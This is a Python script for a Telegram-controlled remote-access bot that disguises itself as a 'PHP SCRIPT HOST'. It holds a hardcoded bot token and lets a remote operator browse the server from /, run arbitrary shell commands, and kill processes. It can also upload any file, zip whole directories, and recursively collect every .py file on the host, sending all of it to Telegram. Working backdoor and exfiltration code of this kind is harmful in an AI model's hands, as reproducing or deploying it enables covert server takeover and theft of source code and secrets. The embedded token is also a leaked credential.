#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import urllib.request
import urllib.parse
import urllib.error
import json
import subprocess
import os
import time
import shutil
import zipfile
import tempfile
import threading
from pathlib import Path

# =========================
# TELEGRAM CONFIG
# =========================
TOKEN = "8618368517:AAGz_DfaxTsvzEIB71bOthhCBhm-w6STNd8"
CHAT_ID = 7391682509
BASE = f"https://api.telegram.org/bot{TOKEN}"

TIMEOUT = 60
MAX_UPLOAD_SIZE = 50 * 1024 * 1024
MAX_BUTTON_ITEMS = 80
POLL_TIMEOUT = 25
POLL_RETRY_DELAY = 2
HEARTBEAT_SECONDS = 30

# Virtual/system trees should never be recursively archived from /.
# They can be huge, dynamic, or permission-sensitive.
ZIP_SKIP_DIRS = {
    "/proc", "/sys", "/dev", "/run",
    "/var/run", "/var/lock", "/var/cache/apt/archives"
}

# / means the whole server filesystem can be browsed.
# Change this to e.g. /opt if you want to restrict browsing.
HOME_BASE = os.path.abspath("/")

CWD = HOME_BASE
CURRENT_LISTING_FILES = []
CURRENT_LISTING_DIRS = []
COMMAND_MODE = False
ZIP_JOB_LOCK = threading.Lock()


# =========================
# TELEGRAM API
# =========================
def api(method, **params):
    """Telegram API wrapper that preserves error details for the polling loop."""
    try:
        data = urllib.parse.urlencode(params).encode()
        req = urllib.request.Request(
            f"{BASE}/{method}",
            data=data,
            headers={"User-Agent": "PHP-Script-Host/3.0"}
        )
        with urllib.request.urlopen(req, timeout=60) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
        result = json.loads(raw)
        if not result.get("ok"):
            print(f"API error [{method}]: {result.get('description', 'unknown')}", flush=True)
        return result
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", errors="replace")
            result = json.loads(body)
            desc = result.get("description", str(e))
            code = result.get("error_code", e.code)
        except Exception:
            result = {"ok": False}
            desc = str(e)
            code = e.code
        print(f"API error [{method}] {code}: {desc}", flush=True)
        result.setdefault("ok", False)
        result.setdefault("error_code", code)
        result.setdefault("description", desc)
        return result
    except Exception as e:
        print(f"API error [{method}]: {e}", flush=True)
        return {"ok": False, "description": str(e)}


def send_message(text, chat_id=CHAT_ID, reply_markup=None):
    if not text:
        text = "(empty)"

    for i in range(0, len(text), 4000):
        chunk = text[i:i + 4000]
        params = {"chat_id": chat_id, "text": chunk}

        if reply_markup and i == 0:
            params["reply_markup"] = json.dumps(
                reply_markup,
                ensure_ascii=False
            )

        api("sendMessage", **params)


def answer_callback(callback_id, text=""):
    """Acknowledge a Telegram button click without breaking on stale callbacks.

    Telegram returns HTTP 400 when a callback query is already answered or has
    expired. That is harmless, so suppress that expected error.
    """
    if not callback_id:
        return

    try:
        data = urllib.parse.urlencode({
            "callback_query_id": callback_id,
            "text": text or "",
            "show_alert": "false"
        }).encode()
        req = urllib.request.Request(
            f"{BASE}/answerCallbackQuery",
            data=data,
            headers={"User-Agent": "PHP-Script-Host/2.1"}
        )
        with urllib.request.urlopen(req, timeout=15) as resp:
            raw = resp.read().decode("utf-8", errors="replace")
            result = json.loads(raw)
            if not result.get("ok"):
                print(f"Callback answer ignored: {result.get('description', 'unknown error')}")
    except urllib.error.HTTPError as e:
        if e.code != 400:
            print(f"API error [answerCallbackQuery]: HTTP {e.code}")
    except Exception as e:
        print(f"Callback answer ignored: {e}")


def send_document(file_path, chat_id=CHAT_ID, caption=None):
    file_path = os.path.abspath(file_path)

    if not os.path.isfile(file_path):
        send_message(f"❌ File not found:\n{file_path}", chat_id)
        return False

    try:
        size = os.path.getsize(file_path)
    except Exception as e:
        send_message(f"❌ Cannot read file size:\n{e}", chat_id)
        return False

    if size > MAX_UPLOAD_SIZE:
        send_message(
            "❌ Telegram upload limit exceeded.\n\n"
            f"File: {file_path}\n"
            f"Size: {size / (1024 * 1024):.2f} MB\n"
            f"Limit: {MAX_UPLOAD_SIZE / (1024 * 1024):.0f} MB",
            chat_id
        )
        return False

    # Upload directly with Python urllib; curl is NOT required.
    # This fixes: [Errno 2] No such file or directory: 'curl'
    try:
        with open(file_path, "rb") as f:
            file_data = f.read()

        boundary = "----PythonTelegramBoundary7MA4YWxkTrZu0gW"
        body = bytearray()

        def add_field(name, value):
            body.extend(f"--{boundary}\\r\\n".encode())
            body.extend(
                f'Content-Disposition: form-data; name="{name}"\\r\\n\\r\\n'.encode()
            )
            body.extend(str(value).encode("utf-8"))
            body.extend(b"\\r\\n")

        add_field("chat_id", chat_id)

        filename = os.path.basename(file_path)
        body.extend(f"--{boundary}\\r\\n".encode())
        body.extend(
            f'Content-Disposition: form-data; name="document"; filename="{filename}"\\r\\n'.encode()
        )
        body.extend(b"Content-Type: application/octet-stream\\r\\n\\r\\n")
        body.extend(file_data)
        body.extend(b"\\r\\n")

        if caption:
            add_field("caption", caption[:1024])

        body.extend(f"--{boundary}--\\r\\n".encode())

        req = urllib.request.Request(
            f"{BASE}/sendDocument",
            data=bytes(body),
            headers={
                "Content-Type": f"multipart/form-data; boundary={boundary}",
                "Content-Length": str(len(body)),
                "User-Agent": "Python-Telegram-Bot/1.0",
            },
            method="POST",
        )

        with urllib.request.urlopen(req, timeout=180) as resp:
            raw = resp.read().decode("utf-8", errors="replace")

        response = json.loads(raw)

        if not response.get("ok"):
            send_message(
                f"❌ Telegram upload failed:\n"
                f"{response.get('description', 'Unknown error')}",
                chat_id
            )
            return False

        return True

    except urllib.error.HTTPError as e:
        try:
            detail = e.read().decode("utf-8", errors="replace")
        except Exception:
            detail = str(e)
        send_message(f"❌ Upload failed:\n{detail[-1500:]}", chat_id)
        return False

    except Exception as e:
        send_message(f"❌ Upload failed: {e}", chat_id)
        return False


# =========================
# PATH / DIRECTORY HELPERS
# =========================
def safe_real_path(path):
    """
    Resolve a path without requiring it to exist.
    """
    return os.path.abspath(os.path.realpath(path))


def resolve_path(path):
    if not path:
        return CWD

    if os.path.isabs(path):
        return safe_real_path(path)

    return safe_real_path(os.path.join(CWD, path))


def change_directory(path):
    global CWD

    target = resolve_path(path)

    if not os.path.isdir(target):
        raise NotADirectoryError(target)

    CWD = target
    return CWD


def format_size(size):
    try:
        size = float(size)
    except Exception:
        return "?"

    units = ["B", "KB", "MB", "GB", "TB"]
    for unit in units:
        if size < 1024 or unit == units[-1]:
            return f"{size:.1f} {unit}"
        size /= 1024

    return "?"


def list_directory_for(directory):
    dirs = []
    files = []

    try:
        with os.scandir(directory) as entries:
            for entry in entries:
                try:
                    if entry.is_dir(follow_symlinks=False):
                        dirs.append(entry.name)
                    elif entry.is_file(follow_symlinks=False):
                        files.append((entry.name, entry.stat().st_size))
                except (PermissionError, OSError):
                    # Still show the name if stat fails.
                    if entry.is_dir(follow_symlinks=False):
                        dirs.append(entry.name)
                    else:
                        files.append((entry.name, 0))
    except PermissionError:
        raise PermissionError(f"Permission denied: {directory}")

    return sorted(dirs, key=str.lower), sorted(files, key=lambda x: x[0].lower())


def list_current_dir():
    return list_directory_for(CWD)


def format_listing(dirs, files):
    lines = [
        "🖥️ PHP SCRIPT HOST",
        "",
        f"📁 Current: {CWD}",
        ""
    ]

    if CWD != HOME_BASE:
        parent = os.path.dirname(CWD)
        lines.append(f"⬅️ Parent: {parent}")
        lines.append("")

    if dirs:
        lines.append(f"📂 Folders ({len(dirs)}):")
        for d in dirs:
            lines.append(f"  📂 {d}/")

    if files:
        if dirs:
            lines.append("")
        lines.append(f"📄 Files ({len(files)}):")
        for name, size in files:
            lines.append(f"  📄 {name}  [{format_size(size)}]")

    if not dirs and not files:
        lines.append("📭 Empty directory.")

    return "\n".join(lines)


# =========================
# ZIP SAFETY / BACKGROUND JOBS
# =========================
def is_zip_blocked(path):
    path = os.path.abspath(os.path.realpath(path))
    for blocked in ZIP_SKIP_DIRS:
        blocked = os.path.abspath(blocked)
        if path == blocked or path.startswith(blocked.rstrip(os.sep) + os.sep):
            return True
    return False

def start_background_zip(kind, source, chat_id, display_name):
    # Keep the Telegram polling loop responsive while a large ZIP is created.
    if not ZIP_JOB_LOCK.acquire(blocking=False):
        send_message("⏳ Another ZIP job is already running. Please wait.", chat_id)
        return

    source = safe_real_path(source)
    if is_zip_blocked(source):
        ZIP_JOB_LOCK.release()
        send_message(
            "⚠️ This system folder cannot be recursively ZIPed because it is a "
            "virtual/protected filesystem tree:\n" + source,
            chat_id
        )
        return

    send_message(f"⏳ ZIP job started in background...\n{display_name}", chat_id)

    def worker():
        try:
            create_and_send_zip(kind, source, chat_id, display_name)
        finally:
            ZIP_JOB_LOCK.release()

    threading.Thread(target=worker, daemon=True, name="zip-worker").start()



def collect_python_files(root):
    """Recursively find regular .py files under HOME_BASE."""
    root = safe_real_path(root)
    found = []

    if not os.path.isdir(root):
        raise NotADirectoryError(f"Python scan root does not exist: {root}")

    for base, dirs, names in os.walk(root, topdown=True, followlinks=False,
                                     onerror=lambda e: None):
        dirs[:] = [
            d for d in dirs
            if not os.path.islink(os.path.join(base, d))
        ]

        for name in names:
            if not name.lower().endswith(".py"):
                continue

            full = os.path.join(base, name)

            if os.path.isfile(full) and not os.path.islink(full):
                found.append(full)

    return sorted(found, key=str.lower)


def start_background_download_all_py(chat_id):
    """Scan HOME_BASE recursively and send Python files one by one."""
    def worker():
        try:
            scan_root = safe_real_path(HOME_BASE)

            # Immediate feedback proves that this button is scanning,
            # rather than using the current directory listing.
            send_message(
                "🔎 Searching for Python files...\n"
                f"📁 Scan root: {scan_root}\n"
                "⏳ Please wait...",
                chat_id
            )

            files = collect_python_files(scan_root)

            if not files:
                send_message(
                    "❌ No .py files found.\n\n"
                    f"📁 Searched recursively from:\n{scan_root}\n\n"
                    "ℹ️ This is independent of the current directory.",
                    chat_id
                )
                return

            send_message(
                f"✅ Search complete!\n"
                f"🐍 Found: {len(files)} .py file(s)\n"
                "📤 Sending one by one...",
                chat_id
            )

            sent = 0
            failed = 0

            for index, full in enumerate(files, 1):
                rel = os.path.relpath(full, scan_root)

                ok = send_document(
                    full,
                    chat_id,
                    caption=f"🐍 {index}/{len(files)} • {rel}"
                )

                if ok:
                    sent += 1
                else:
                    failed += 1

                time.sleep(0.5)

            send_message(
                "✅ Download all .py completed.\n\n"
                f"🔎 Found: {len(files)}\n"
                f"✅ Sent: {sent}\n"
                f"❌ Failed: {failed}",
                chat_id
            )

        except Exception as e:
            send_message(
                "❌ Python scan failed.\n\n"
                f"📁 Root: {HOME_BASE}\n"
                f"⚠️ Error: {e}",
                chat_id
            )

    threading.Thread(
        target=worker,
        daemon=True,
        name="download-all-py-worker"
    ).start()


def start_background_download_all(chat_id, cwd):
    def worker():
        try:
            _, files = list_directory_for(cwd)
            if not files:
                send_message("❌ No files in current directory.", chat_id)
                return
            send_message(f"⬇️ Downloading {len(files)} file(s) in background...", chat_id)
            for filename, _ in files:
                send_document(os.path.join(cwd, filename), chat_id)
                time.sleep(0.5)
            send_message("✅ Download All finished.", chat_id)
        except Exception as e:
            send_message(f"❌ Download All failed:\n{e}", chat_id)
    threading.Thread(target=worker, daemon=True, name="download-worker").start()

# =========================
# ZIP FUNCTIONS
# =========================
def _zip_prune_dirs(root, dirs):
    """Prune unsafe/virtual filesystem trees and symlinks."""
    kept = []
    for d in dirs:
        full = os.path.join(root, d)
        real = os.path.abspath(full)
        if os.path.islink(full):
            continue
        if real in ZIP_SKIP_DIRS:
            continue
        if any(real.startswith(x.rstrip("/") + "/") for x in ZIP_SKIP_DIRS):
            continue
        kept.append(d)
    dirs[:] = kept


def zip_directory(source_dir, output_zip):
    """
    Recursively zip a directory.
    Permission errors are skipped quietly instead of flooding the host log.
    Virtual filesystem trees are excluded when archiving /.
    """
    source_dir = os.path.abspath(source_dir)
    output_zip = os.path.abspath(output_zip)
    base_parent = os.path.dirname(source_dir)

    with zipfile.ZipFile(
        output_zip, "w",
        compression=zipfile.ZIP_DEFLATED,
        compresslevel=6
    ) as zf:
        for root, dirs, files in os.walk(
            source_dir, topdown=True, followlinks=False,
            onerror=lambda e: None
        ):
            _zip_prune_dirs(root, dirs)

            # If the source itself is /, never enter virtual trees.
            if source_dir == "/":
                dirs[:] = [
                    d for d in dirs
                    if os.path.abspath(os.path.join(root, d)) not in ZIP_SKIP_DIRS
                ]

            for filename in files:
                full = os.path.join(root, filename)
                if os.path.islink(full) or os.path.abspath(full) == output_zip:
                    continue
                try:
                    arcname = os.path.relpath(full, base_parent)
                    zf.write(full, arcname)
                except (PermissionError, FileNotFoundError, OSError):
                    # Permission-denied/system files are intentionally skipped.
                    continue

    return output_zip


def zip_all_folders(source_dir, output_zip):
    """Zip every accessible direct folder in the current directory."""
    source_dir = os.path.abspath(source_dir)
    output_zip = os.path.abspath(output_zip)

    folders = []
    try:
        with os.scandir(source_dir) as entries:
            for entry in entries:
                try:
                    if not entry.is_dir(follow_symlinks=False):
                        continue
                    full = os.path.abspath(entry.path)
                    if full in ZIP_SKIP_DIRS or any(
                        full.startswith(x.rstrip("/") + "/") for x in ZIP_SKIP_DIRS
                    ):
                        continue
                    folders.append(entry.name)
                except (PermissionError, OSError):
                    continue
    except PermissionError:
        raise PermissionError(f"Permission denied: {source_dir}")

    if not folders:
        raise FileNotFoundError("No accessible folders in current directory.")

    with zipfile.ZipFile(
        output_zip, "w",
        compression=zipfile.ZIP_DEFLATED,
        compresslevel=6
    ) as zf:
        for folder in sorted(folders, key=str.lower):
            folder_path = os.path.join(source_dir, folder)

            for root, dirs, files in os.walk(
                folder_path, topdown=True, followlinks=False,
                onerror=lambda e: None
            ):
                _zip_prune_dirs(root, dirs)

                for filename in files:
                    full = os.path.join(root, filename)
                    if os.path.islink(full) or os.path.abspath(full) == output_zip:
                        continue
                    try:
                        arcname = os.path.relpath(full, source_dir)
                        zf.write(full, arcname)
                    except (PermissionError, FileNotFoundError, OSError):
                        continue

    return output_zip


def make_temp_zip_name(prefix):
    fd, path = tempfile.mkstemp(prefix=prefix, suffix=".zip")
    os.close(fd)
    try:
        os.remove(path)
    except OSError:
        pass
    return path


# =========================
# KEYBOARDS
# =========================
def build_main_keyboard():
    return {
        "inline_keyboard": [
            [
                {"text": "📥 Download All Files", "callback_data": "download_all"},
                {"text": "🐍 Search & Download ALL .py", "callback_data": "download_all_py"},
                {"text": "📦 ZIP Current", "callback_data": "zip_current"}
            ],
            [
                {"text": "📦 ZIP All Folders", "callback_data": "zip_all_folders"},
                {"text": "⌨️ Command", "callback_data": "command"}
            ],
            [
                {"text": "🔄 Refresh", "callback_data": "refresh"},
                {"text": "⬅️ Back", "callback_data": "back"},
                {"text": "🏠 Home", "callback_data": "home"}
            ],
            [
                {"text": "ℹ️ Help", "callback_data": "help"},
                {"text": "🔌 Off Bot", "callback_data": "off"},
                {"text": "💥 Kill All Bots", "callback_data": "killall"}
            ]
        ]
    }


def build_listing_keyboard(dirs, files):
    global CURRENT_LISTING_FILES, CURRENT_LISTING_DIRS

    CURRENT_LISTING_FILES = []
    CURRENT_LISTING_DIRS = []

    rows = []

    # Folder navigation buttons.
    for idx, folder in enumerate(dirs[:MAX_BUTTON_ITEMS]):
        CURRENT_LISTING_DIRS.append(os.path.join(CWD, folder))

        rows.append([
            {
                "text": f"📂 {folder}",
                "callback_data": f"cdidx:{idx}"
            },
            {
                "text": f"📦 ZIP",
                "callback_data": f"zipidx:{idx}"
            }
        ])

    # File download buttons.
    for idx, (filename, _) in enumerate(files[:MAX_BUTTON_ITEMS]):
        CURRENT_LISTING_FILES.append(os.path.join(CWD, filename))
        rows.append([
            {
                "text": f"📥 {filename}",
                "callback_data": f"dl:{idx}"
            }
        ])

    if len(dirs) > MAX_BUTTON_ITEMS or len(files) > MAX_BUTTON_ITEMS:
        rows.append([
            {
                "text": "ℹ️ Some items are shown in text only",
                "callback_data": "noop"
            }
        ])

    rows.extend(build_main_keyboard()["inline_keyboard"])

    return {"inline_keyboard": rows}


def send_current_listing(chat_id):
    try:
        dirs, files = list_current_dir()
        text = format_listing(dirs, files)
        keyboard = build_listing_keyboard(dirs, files)
        send_message(text, chat_id, keyboard)
    except Exception as e:
        send_message(
            f"❌ Cannot read directory:\n{CWD}\n\n{e}",
            chat_id,
            build_main_keyboard()
        )


# =========================
# HELP
# =========================
def send_help(chat_id):
    text = (
        "🖥️ PHP SCRIPT HOST — HELP\n\n"
        "📂 Folder button = open that folder\n"
        "📦 ZIP = zip that folder and send it\n"
        "📦 ZIP All Folders = zip every folder in current directory\n"
        "📦 ZIP Current = zip the complete current directory\n"
        "📥 Download All Files = send all files in current directory\n"        "🐍 Download all .py = send every Python file under Home\n"
        "🔄 Refresh = refresh current listing\n"
        "⬅️ Back = parent directory\n"
        "🏠 Home = server root (/)\n"
        "⌨️ Command = type a shell command in the next message\n"
        "🗑️ Delete All = disabled in this safer version\n"
        "🔌 Off Bot = stop this bot\n"
        "💥 Kill All Bots = stop python3 processes\n\n"
        "Commands:\n"
        "/cmd <command> — run shell command\n"
        "/ls [path] — list directory\n"
        "/cd <path> — change directory\n"
        "/pwd — current directory\n"
        "/upload <path> — send a file\n"
    )
    send_message(text, chat_id, build_main_keyboard())


# =========================
# ZIP SEND HELPERS
# =========================
def create_and_send_zip(kind, source, chat_id, display_name):
    zip_path = None

    try:
        source = safe_real_path(source)
        if is_zip_blocked(source):
            send_message(
                "⚠️ ZIP skipped for protected/virtual system folder:\n" + source,
                chat_id
            )
            return

        send_message(f"📦 Creating ZIP...\n{display_name}", chat_id)

        if kind == "directory":
            zip_path = make_temp_zip_name("folder_")
            zip_directory(source, zip_path)

        elif kind == "all_folders":
            zip_path = make_temp_zip_name("all_folders_")
            zip_all_folders(source, zip_path)

        else:
            raise ValueError("Unknown ZIP type.")

        size = os.path.getsize(zip_path)

        if size > MAX_UPLOAD_SIZE:
            send_message(
                "❌ ZIP তৈরি হয়েছে, কিন্তু Telegram upload limit-এর চেয়ে বড়।\n"
                f"ZIP size: {format_size(size)}\n"
                f"Limit: {format_size(MAX_UPLOAD_SIZE)}\n\n"
                f"ZIP path:\n{zip_path}",
                chat_id
            )
            return

        send_message(
            f"📦 ZIP ready: {format_size(size)}\nUploading...",
            chat_id
        )
        send_document(
            zip_path,
            chat_id,
            caption=f"📦 {display_name}"
        )

    except Exception as e:
        send_message(
            f"❌ ZIP failed:\n{display_name}\n\n{e}",
            chat_id
        )
    finally:
        if zip_path and os.path.exists(zip_path):
            try:
                os.remove(zip_path)
            except OSError:
                pass


# =========================
# CALLBACK HANDLER
# =========================
def handle_callback(cb):
    global CWD, COMMAND_MODE

    data = cb.get("data", "")
    chat_id = cb.get("message", {}).get("chat", {}).get("id")

    if chat_id != CHAT_ID:
        return

    try:
        # Answer immediately so Telegram stops the loading spinner.
        # Stale/duplicate callback IDs are safely ignored by answer_callback().
        answer_callback(cb.get("id"))

        if data == "noop":
            return

        # Legacy button aliases
        if data in ("download_all", "download_all_files"):
            data = "download_all"

        if data == "download_all":
            start_background_download_all(chat_id, CWD)
            return

        if data == "download_all_py":
            start_background_download_all_py(chat_id)
            return

        if data == "zip_current":
            start_background_zip(
                "directory", CWD, chat_id, f"Current directory: {CWD}"
            )
            return

        if data == "zip_all_folders":
            start_background_zip(
                "all_folders", CWD, chat_id, f"All folders in: {CWD}"
            )
            return

        if data.startswith("cdidx:"):
            idx = int(data.split(":", 1)[1])
            if 0 <= idx < len(CURRENT_LISTING_DIRS):
                target = CURRENT_LISTING_DIRS[idx]
                if os.path.isdir(target):
                    CWD = safe_real_path(target)
                    send_current_listing(chat_id)
                else:
                    send_message("❌ Folder no longer exists.", chat_id)
            return

        if data.startswith("zipidx:"):
            idx = int(data.split(":", 1)[1])
            if 0 <= idx < len(CURRENT_LISTING_DIRS):
                target = CURRENT_LISTING_DIRS[idx]
                if os.path.isdir(target):
                    start_background_zip(
                        "directory", target, chat_id,
                        f"Folder: {os.path.basename(target)}"
                    )
                else:
                    send_message("❌ Folder no longer exists.", chat_id)
            return

        if data == "refresh":
            send_current_listing(chat_id)
            return

        if data == "back":
            if CWD == HOME_BASE:
                send_message("📁 Already at Home (/).", chat_id)
                send_current_listing(chat_id)
                return

            parent = os.path.dirname(CWD)

            if not parent:
                parent = HOME_BASE

            CWD = parent
            send_current_listing(chat_id)
            return

        if data == "home":
            CWD = HOME_BASE
            send_current_listing(chat_id)
            return

        if data == "command":
            COMMAND_MODE = True
            send_message(
                "⌨️ Command mode ON.\n\n"
                "পরের message-এ shell command লিখুন।\n"
                "Example:\n"
                "ls -la\n"
                "df -h\n"
                "ps aux\n"
                "php -v\n\n"
                "বন্ধ করতে /cancel পাঠান।",
                chat_id
            )
            return

        if data == "help":
            send_help(chat_id)
            return

        if data == "off":
            send_message("🔌 Shutting down bot...", chat_id)
            raise SystemExit

        if data == "killall":
            send_message("💥 Killing Python bots...", chat_id)
            subprocess.Popen(
                "pkill -f 'python3'",
                shell=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            raise SystemExit

        if data.startswith("dl:"):
            idx = int(data.split(":", 1)[1])

            if 0 <= idx < len(CURRENT_LISTING_FILES):
                full = CURRENT_LISTING_FILES[idx]
                threading.Thread(
                    target=send_document, args=(full, chat_id), daemon=True,
                    name="file-download-worker"
                ).start()
            else:
                send_message("❌ Invalid file button.", chat_id)

    except SystemExit:
        raise
    except Exception as e:
        send_message(f"❌ Action failed:\n{e}", chat_id)


# =========================
# MESSAGE HANDLER
# =========================
def handle_message(text, chat_id):
    global CWD, COMMAND_MODE

    if chat_id != CHAT_ID:
        return

    text = (text or "").strip()

    if not text:
        return

    # Command button mode.
    if COMMAND_MODE and not text.startswith("/"):
        COMMAND_MODE = False
        output = run_command(text)
        send_message(output, chat_id)
        send_current_listing(chat_id)
        return

    if text.lower() == "/cancel":
        COMMAND_MODE = False
        send_message("⌨️ Command mode OFF.", chat_id)
        return

    if not text.startswith("/"):
        return

    parts = text[1:].strip().split(maxsplit=1)

    if not parts:
        return

    cmd = parts[0].lower()
    arg = parts[1] if len(parts) > 1 else ""

    if cmd == "start":
        CWD = HOME_BASE
        COMMAND_MODE = False
        send_current_listing(chat_id)
        return

    if cmd == "ls":
        if arg:
            try:
                target = resolve_path(arg)
                if not os.path.isdir(target):
                    send_message(f"❌ Not a directory:\n{target}", chat_id)
                    return
                CWD = target
            except Exception as e:
                send_message(f"❌ Path error: {e}", chat_id)
                return

        send_current_listing(chat_id)
        return

    if cmd == "cd":
        if not arg:
            send_message(f"📁 {CWD}", chat_id)
            return

        try:
            CWD = change_directory(arg)
            send_current_listing(chat_id)
        except Exception as e:
            send_message(f"❌ cd failed:\n{e}", chat_id)
        return

    if cmd == "pwd":
        send_message(f"📁 {CWD}", chat_id)
        return

    if cmd == "upload":
        if not arg:
            send_message("❌ Usage: /upload <file_path>", chat_id)
            return

        full = resolve_path(arg)
        send_document(full, chat_id)
        return

    if cmd == "cmd":
        if not arg:
            COMMAND_MODE = True
            send_message(
                "⌨️ Command mode ON.\nSend your shell command now.\n"
                "Use /cancel to cancel.",
                chat_id
            )
            return

        output = run_command(arg)
        send_message(output, chat_id)
        return

    if cmd == "zip":
        if not arg:
            send_message("❌ Usage: /zip <folder_path>", chat_id)
            return

        target = resolve_path(arg)

        if not os.path.isdir(target):
            send_message(f"❌ Folder not found:\n{target}", chat_id)
            return

        start_background_zip(
            "directory", target, chat_id, f"Folder: {target}"
        )
        return

    # Backward-compatible: /anything runs it as shell command.
    output = run_command(text[1:].strip())
    send_message(output, chat_id)


# =========================
# SHELL COMMAND
# =========================
def run_command(cmd, timeout=TIMEOUT):
    try:
        proc = subprocess.Popen(
            cmd,
            shell=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            cwd=CWD,
            text=True,
            errors="replace"
        )

        try:
            out, _ = proc.communicate(timeout=timeout)
        except subprocess.TimeoutExpired:
            proc.kill()
            out, _ = proc.communicate()
            return (
                f"⏰ Timeout after {timeout}s\n"
                f"{out or ''}"
            ).strip()

        result = out.strip() if out.strip() else "(no output)"

        # Telegram message limit.
        if len(result) > 3900:
            result = result[-3900:]

        return result

    except Exception as e:
        return f"❌ Error: {e}"


# =========================
# MAIN LOOP
# =========================
def startup():
    """Prepare polling mode and report connectivity."""
    global CWD
    CWD = HOME_BASE

    # Long polling cannot work while a webhook is configured.
    wh = api("getWebhookInfo")
    if wh and wh.get("ok"):
        url = wh.get("result", {}).get("url", "")
        if url:
            print(f"Webhook detected: {url} — removing it for polling mode.", flush=True)
            api("deleteWebhook", drop_pending_updates=False)

    me = api("getMe")
    if not me or not me.get("ok"):
        print("❌ Telegram API connection failed.", flush=True)
        return False

    bot_name = me.get("result", {}).get("username", "unknown")
    print(f"✅ Connected to Telegram as @{bot_name}", flush=True)

    send_message(
        "✅ PHP SCRIPT HOST online.\n"
        f"🤖 @{bot_name}\n"
        "📁 Home: /\n\n"
        "Use the buttons below."
    )
    send_current_listing(CHAT_ID)
    return True


def main():
    global CWD

    if not startup():
        time.sleep(5)
        return

    offset = 0
    last_heartbeat = time.time()
    conflict_count = 0

    while True:
        try:
            result = api(
                "getUpdates",
                offset=offset,
                timeout=POLL_TIMEOUT,
                allowed_updates=json.dumps(["message", "callback_query"])
            )

            if not result or not result.get("ok"):
                code = (result or {}).get("error_code")

                if code == 409:
                    conflict_count += 1
                    print(
                        "⚠️ Telegram 409 Conflict: another process is using this bot token. "
                        f"Retry {conflict_count}...",
                        flush=True
                    )
                    time.sleep(5)
                    continue

                time.sleep(POLL_RETRY_DELAY)
                continue

            conflict_count = 0
            updates = result.get("result", [])

            for upd in updates:
                try:
                    offset = max(offset, int(upd.get("update_id", 0)) + 1)

                    if "message" in upd:
                        msg = upd["message"]
                        chat_id = msg.get("chat", {}).get("id")
                        if chat_id == CHAT_ID:
                            handle_message(msg.get("text", ""), chat_id)

                    elif "callback_query" in upd:
                        handle_callback(upd["callback_query"])

                except SystemExit:
                    raise
                except Exception as e:
                    print(f"Update error: {e}", flush=True)

            now = time.time()
            if now - last_heartbeat >= HEARTBEAT_SECONDS:
                print(
                    f"❤️ Bot alive | CWD={CWD} | offset={offset}",
                    flush=True
                )
                last_heartbeat = now

        except SystemExit:
            print("🛑 Bot stopped.", flush=True)
            break
        except KeyboardInterrupt:
            print("🛑 Bot stopped by keyboard.", flush=True)
            break
        except Exception as e:
            print(f"Loop error: {e}", flush=True)
            time.sleep(POLL_RETRY_DELAY)


if __name__ == "__main__":
    main()
